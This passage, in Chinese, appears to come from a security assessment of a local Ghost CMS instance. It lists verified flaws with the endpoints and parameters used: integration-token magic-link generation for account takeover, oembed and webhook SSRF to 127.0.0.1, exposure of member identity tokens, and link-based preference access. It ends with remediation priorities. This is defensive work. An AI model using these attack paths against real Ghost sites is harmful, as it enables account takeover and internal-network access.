  - 创建返回 `200`
  - 成功创建 `Integration Token Offer POC`
- 处置：
  - 已将 PoC offer 改为 `archived`
- 结论：`integration token` 可直接影响优惠与营销策略

### V-11 `integration token` 可读取敏感运营数据与所有者邮箱

- 接口：`GET /ghost/api/admin/explore`
- 验证方式：
  - 使用 integration token 调用
- 结果：
  - 成功返回 `explore` 对象
  - 包含 `owner_email`
  - 包含 `total_members`
  - 包含 `mrr_stats`
- 结论：integration token 可读取非必要的敏感经营信息

### V-12 `integration token` 可为任意 member 生成登录 magic link

- 接口：`GET /ghost/api/admin/members/:id/signin_urls`
- 验证方式：
  - 使用 integration token 请求 member `00000000cf0be14705418f4a`
- 结果：
  - 返回 `200`
  - 响应中包含可直接使用的 `members/?token=...&action=signin` 链接
- 结论：这是已实锤的高危账户接管能力

### V-13 开发环境下 `oembed` 可抓取本机资源

- 接口：`GET /ghost/api/admin/oembed?url=http://127.0.0.1:2368/&type=bookmark`
- 验证方式：
  - 使用后台 session
  - 目标 URL 指向本机 Ghost 首页
- 结果：
  - 返回 `200`
  - 成功解析并回显本机站点的 `title`、`description`、`author`、`thumbnail`
- 结论：当前开发环境下，`oembed` 确实可作为本机 SSRF 入口

### V-14 webhook 可指向本机并被 Ghost 实际 POST 触发

- 接口：
  - `POST /ghost/api/admin/webhooks`
  - 后续业务事件触发 `page.added`
- 验证方式：
  - 创建 webhook：
    - `event = page.added`
    - `target_url = http://127.0.0.1:8026/webhook-poc`
  - 创建临时 draft 页面触发事件
  - 检查本地 mock 接收日志
- 结果：
  - webhook 创建返回 `201`
  - 触发页创建返回 `201`
  - 本地 mock 收到 `POST /webhook-poc`
  - 请求头中包含 `X-Ghost-Signature`
- 处置：
  - 已删除临时页面
  - 已删除临时 webhook
- 结论：Ghost 确实会对本机地址发起服务端 POST，请按存储型 SSRF / 出站回调滥用处理

### V-15 `/members/api/session` 会返回可复用的 member identity token

- 接口：`GET /members/api/session`
- 验证方式：
  - 匿名请求
  - 使用真实 member magic link 建立 session 后再请求
- 结果：
  - 匿名返回 `204`
  - 登录 member 后返回 `200`，响应体是 JWT identity token
- 结论：该接口会把 cookie session 兑换成可被脚本直接消费的 bearer token

### V-16 返回的 identity token 可直接驱动其他 member API

- 接口：`POST /members/api/member/offers/`
- 验证方式：
  - 读取 `/members/api/session` 返回的 identity token
  - 将其放入请求体调用 member offers 接口
- 结果：
  - 返回 `200`
- 结论：`/members/api/session` 返回的 token 具有真实可利用价值，不是无害展示数据

### V-17 `uuid + key` 可无登录读取 member newsletter 偏好

- 接口：`GET /members/api/member/newsletters?uuid=...&key=...`
- 验证方式：
  - 使用 member 记录中的 `uuid` 与 `unsubscribe_url` 内 `key`
- 结果：
  - 返回 `200`
  - 回显 `email`、`name`、`newsletters`、`enable_comment_notifications`
- 结论：持有链接即可读取 member 偏好信息

### V-18 `uuid + key` 可无登录修改 member newsletter/通知偏好

- 接口：`PUT /members/api/member/newsletters?uuid=...&key=...`
- 验证方式：
  - 使用同一 `uuid + key`
  - 修改 `enable_comment_notifications`
- 结果：
  - 返回 `200`
  - 成功把该值从 `true` 改为 `false`
- 处置：
  - 已恢复为 `true`
- 结论：这是已验证的持有式写面

## 本轮未验证成功的项目

- `POST /members/api/create-stripe-billing-portal-session/`
  - 本地触发到 `500`
  - 当前环境不足以验证 `returnUrl` 开放跳转

- `POST /members/api/create-stripe-update-session/`
  - 本地仅得到 `400`
  - 当前环境不足以完整验证 `successUrl/cancelUrl` 风险

- `POST /ghost/api/admin/db`
  - 未进行破坏性导入测试

- `POST /ghost/api/admin/members/upload`
  - 未进行大文件压测

## 建议优先级

### P0

- 收紧 `integration token` 权限模型，禁止其访问或写入：
  - `pages`
  - `newsletters`
  - `tiers`
  - `offers`
  - `explore`
  - `members/:id/signin_urls`
- 移除或重构 `GET /members/api/session` 的 bearer token 暴露模式
- 评估并收紧 `uuid + key` 持有式写面

### P1

- 修复后台密码重置和后台用户邮箱枚举
- 收缩 `email_previews` 使用范围并强化审计
- 对 webhook `target_url` 增加 host allowlist / 私网限制 / egress policy

### P2

- 生产与开发环境统一外联安全模型，避免开发态对 localhost/private IP 放行
